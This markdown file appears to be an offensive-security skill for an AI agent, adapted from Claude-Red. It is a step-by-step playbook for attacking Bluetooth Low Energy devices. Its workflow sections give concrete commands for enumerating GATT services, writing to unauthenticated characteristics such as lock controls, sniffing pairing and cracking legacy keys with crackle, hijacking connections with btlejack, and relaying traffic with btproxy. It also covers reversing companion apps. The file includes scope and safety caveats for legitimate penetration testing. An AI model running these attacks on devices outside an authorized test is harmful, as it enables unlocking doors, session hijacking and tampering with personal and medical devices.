---
name: offensive-bluetooth-ble
description: 'Attacks Bluetooth Low Energy (BLE) devices that treat the radio link as the trust
  boundary. Covers GATT service/characteristic enumeration, unauthenticated read/write/notify
  on privileged characteristics (smart locks, bulbs, wearables, medical telemetry), pairing-method
  identification and Just-Works downgrade, LE Legacy Pairing key recovery with crackle vs the
  strong ECDH of LE Secure Connections, sniffing the pairing exchange with Sniffle (TI CC1352),
  Ubertooth One, or nRF Sniffer, active MITM/relay during pairing (btlejack, GATTacker, btproxy),
  proximity/relay abuse against phone-as-key systems, and companion-app reversing (jadx) to recover
  proprietary command formats. Use when the in-scope asset pairs over BLE — IoT devices, smart
  locks, fitness trackers, medical devices, or beacons. Activates for GATT, characteristic UUID,
  Just Works, LE Legacy Pairing, crackle, Sniffle, Ubertooth, btlejack, gatttool, and bettercap
  ble.recon.

  '
domain: cybersecurity
subdomain: wireless-security
tags:
- ble
- bluetooth-low-energy
- gatt
- pairing
- just-works
- crackle
- sniffle
- ubertooth
- ATT&CK-T1557
- ATT&CK-T1040
- ATT&CK-T1110.002
- ATT&CK-T1200
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1557
- T1040
- T1110.002
- T1200
related_skills:
- offensive-bluetooth-classic
- offensive-iot
- offensive-mobile
- offensive-zigbee-thread-matter
---
# Offensive: Bluetooth Low Energy (BLE) Attacks

## When to Use

Use this skill when an in-scope device pairs or communicates over **BLE** and you need to test
whether the radio link is the whole security model. BLE exposes state through **GATT** — a tree of
services → characteristics → descriptors. A large fraction of consumer and industrial BLE devices
put privileged operations (unlock, configure, read telemetry) on characteristics that any nearby
peer can read or write, because the vendor assumed proximity equals authorization.

High-value targets: smart locks and garage/gate controllers, phone-as-key car systems (relay
surface), fitness/wearable and beacon devices (config/PII), and medical devices exposing
unauthenticated telemetry or configuration. The most productive real bug is almost always an
**unauthenticated writable characteristic** or a device that forces **Just Works** pairing.

**Authorization:** BLE radiates to any nearby attacker and MITM/relay changes device state. Confirm
the device MAC/name, the physical area, and that active radio (rogue peer, pairing MITM, relay) is
in written scope. Medical/implant work needs coordinated, extra-careful handling — do not disrupt.

## Prerequisites

- A BLE-capable host stack (`bluez`: `bluetoothctl`, `gatttool`) and `bettercap` with the BLE module.
- A sniffer for the pairing exchange: **Sniffle** on a TI CC1352/CC26x2 board, an **Ubertooth One**,
  or a **Nordic nRF Sniffer** (nRF52840 dongle + Wireshark plugin). Host-stack captures miss the
  pairing.
- **crackle** for LE Legacy Pairing key recovery; **btlejack** (Micro:bit) or **GATTacker/btproxy**
  for active hijack/MITM.
- `adb` + `jadx` for companion-app reversing of vendor-defined characteristics.

## The Proof Gate (read first — non-negotiable)

**Observing a characteristic is not exploiting it, and a Just-Works prompt is not a compromise.**
Ground every claim in a state change you caused or data you should not have been able to read.

**NOT a finding:**
- Enumerating the GATT tree — that is discovery; every BLE device advertises its services.
- A characteristic *flagged* writable in the descriptor — the flag is a hypothesis until a write
  actually changes device state.
- "Pairing is Just Works" alone — you must show a resulting MITM/relay or a captured+cracked key.
- crackle printing "LE Secure Connections, cannot recover" — that is the strong path working.

**IS a finding:**
- An unauthenticated write that changes physical state (lock opens, relay toggles), demonstrated.
- Reading data that should require pairing/auth (PII, lock state, keys) from an unbonded peer.
- crackle recovering the LTK from a captured LE Legacy Pairing, then decrypting the session.
- A completed relay/MITM where you are the legitimate peer to both sides and alter GATT traffic.

If pairing is LE Secure Connections and characteristics are properly access-controlled, say so and
pivot to the companion app or firmware (`offensive-iot`).

## Workflow

### Step 1 — Discover and enumerate the GATT tree
```bash
# bettercap BLE recon: list advertising devices, then enumerate one
sudo bettercap -eval "ble.recon on; events.show 30; q"
sudo bettercap -eval "ble.recon on; ble.enum AA:BB:CC:DD:EE:FF; q"

# bluetoothctl interactive path
bluetoothctl
> scan on
> connect AA:BB:CC:DD:EE:FF
> menu gatt
> list-attributes
```
16-bit UUIDs are SIG-standard services (battery, HR); **128-bit UUIDs are vendor-defined** — that
is where custom command channels and your attack surface live.

### Step 2 — Test every characteristic for unauthenticated read/write/notify
```bash
# Enumerate handles, then read each readable characteristic without pairing
gatttool -b AA:BB:CC:DD:EE:FF --characteristics
gatttool -b AA:BB:CC:DD:EE:FF --char-read --handle=0x000e

# Probe a writable characteristic with a crafted value and observe device reaction
gatttool -b AA:BB:CC:DD:EE:FF --char-write-req --handle=0x0010 --value=01
```
Classic hits: a lock's `unlock` characteristic accepting any write, a beacon reconfigurable by any
peer, a wearable leaking PIN/lock-state on read.

### Step 3 — Identify the pairing method
```bash
bluetoothctl
> pair AA:BB:CC:DD:EE:FF
# No prompt at all           -> Just Works (no MITM protection)
# "Confirm passkey NNNNNN"   -> Numeric Comparison (crypto strong)
# "Enter/Display passkey"    -> Passkey Entry
```
Just Works authenticates anyone; Numeric Comparison and Passkey Entry over LE Secure Connections are
strong. LE **Legacy** Pairing (pre-4.2) uses a weak Temporary Key that crackle can brute.

### Step 4 — Sniff and crack the pairing exchange (LE Legacy)
```bash
# Sniffle (TI CC1352) following all three advertising channels into a pcap
python3 sniff_receiver.py -c 37 38 39 -o pairing.pcap
# or Ubertooth
ubertooth-btle -f -c pairing.pcap
# or nRF Sniffer -> Wireshark capture

# Recover the LTK from a captured LE Legacy Pairing, then decrypt the session
crackle -i pairing.pcap -o decrypted.pcap
```
For Just Works / short-passkey LE Legacy Pairing, crackle recovers the key in seconds. For LE Secure
Connections it returns "strong key, no recovery" — accept it and move on.

### Step 5 — Active MITM / relay during pairing
```bash
# btlejack can hijack an existing connection (BBC micro:bit dongles)
btlejack -s                       # scan active connections
btlejack -f 0x<accessaddr> -t     # follow + take over

# GATTacker / btproxy relay: mirror the device to the victim's phone as a rogue peer
sudo python3 btproxy.py -m AA:BB:CC:DD:EE:FF
```
With Just Works you become the legitimate peer to both sides — read and rewrite GATT operations live.

### Step 6 — Reverse the companion app for vendor commands
```bash
adb pull /data/app/com.vendor.app/base.apk .
jadx -d app_src base.apk
grep -rniE "writeCharacteristic|BluetoothGattCharacteristic|setValue" app_src/
```
Match the bytes the app writes against in-air captures to reconstruct the proprietary format; hand
deeper analysis to `offensive-mobile`.

## Pairing & Key-Recovery Reference

| Method | Security | Attacker leverage |
|---|---|---|
| Just Works | No MITM protection | Trivial pairing MITM; crackle recovers LE Legacy TK/LTK |
| Passkey Entry (LE Legacy) | Weak — 6-digit TK | crackle brute-forces the passkey space from a captured pair |
| Passkey Entry (LE Secure Conn) | Strong (ECDH) | No offline key recovery; attack the UI/OOB channel only |
| Numeric Comparison (LE SC) | Strong (ECDH) | Crypto solid; only UI-confusion social attacks |
| Out of Band (NFC/QR) | Strong | Out of scope for an RF-only attacker |

## Validation Gate (before reporting)

1. **What did you actually do?** A state-changing unauthenticated write (show before/after), a read
   of protected data from an unbonded peer, a crackle-recovered LTK with decrypted traffic, or a
   completed relay/MITM. Enumeration and flags are not findings.
2. **What does the victim lose?** Physical control (lock/relay), confidentiality (PII, telemetry),
   or session integrity (MITM). Severity of a door lock opening differs enormously from a bulb
   color write — state which.
3. **Reproducible in scope?** The exact device MAC + firmware reproduces it, the pairing method is
   as recorded, and a second operator can repeat it from these steps.

## Key Concepts

| Term | Definition |
|------|-----------|
| **GATT** | Generic Attribute Profile — the service/characteristic/descriptor tree BLE exposes |
| **Characteristic** | A single value + permission flags (read/write/notify) — the operable unit |
| **Just Works** | Association model with no MITM protection; pairs with any peer |
| **LE Legacy Pairing** | Pre-4.2 pairing with a weak Temporary Key — crackle-recoverable |
| **LE Secure Connections** | 4.2+ ECDH (P-256) pairing; not offline-crackable |
| **LTK** | Long-Term Key that encrypts the bonded link; crackle's target on legacy pairing |

## Tools & Systems

- **bettercap (ble.recon / ble.enum)** — discovery and GATT enumeration
- **gatttool / bluetoothctl** — per-characteristic read/write and pairing-method probing
- **Sniffle (CC1352) / Ubertooth One / nRF Sniffer** — capture the over-the-air pairing exchange
- **crackle** — recover the LTK from captured LE Legacy Pairing
- **btlejack / GATTacker / btproxy** — connection hijack and pairing MITM/relay
- **adb + jadx** — pull and decompile the companion app for proprietary command formats

## Common Pitfalls

- **Calling GATT enumeration a vulnerability.** Advertising the service tree is normal — only an
  unauthenticated privileged operation or a crackable pairing is a finding.
- **Trying to crack LE Secure Connections.** ECDH pairing is not offline-recoverable; crackle will
  tell you so — do not report a "cracked" LTK you did not get.
- **Sniffing with the host stack.** `bluetoothctl` cannot capture the pairing; you need Sniffle /
  Ubertooth / nRF on all three advertising channels, and you must catch the pair in progress.
- **Assuming a writable flag means impact.** Test the write and observe device state — many writable
  characteristics are inert or validated server-side.
- **Ignoring bonding.** A device that requires bonding before exposing a characteristic is behaving
  correctly; unbonded access is the bug.
- **Disrupting medical/implant devices.** Read-only, coordinated handling only — never toggle state
  on a device that affects a person's health.

## Related Skills & Chains

- **offensive-bluetooth-classic** — the BR/EDR sibling for devices that also expose Classic profiles
  (SPP, HFP, HID); enumerate both radios on dual-mode hardware.
- **offensive-iot** — firmware extraction (chip-off / dumps) to recover a hardcoded LTK or the
  vendor command format when the app path stalls.
- **offensive-mobile** — deeper companion-app analysis (certificate pinning, key storage) than the
  quick jadx grep in Step 6.
- **offensive-zigbee-thread-matter** — Matter commissioning starts over BLE, so BLE-MITM here chains
  directly into a Matter onboarding attack.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public research
(Mike Ryan's crackle / BLE pairing analysis, NCC Group Sniffle, and the Bluetooth Core Specification
5.x Vol 3 GATT/SMP).*
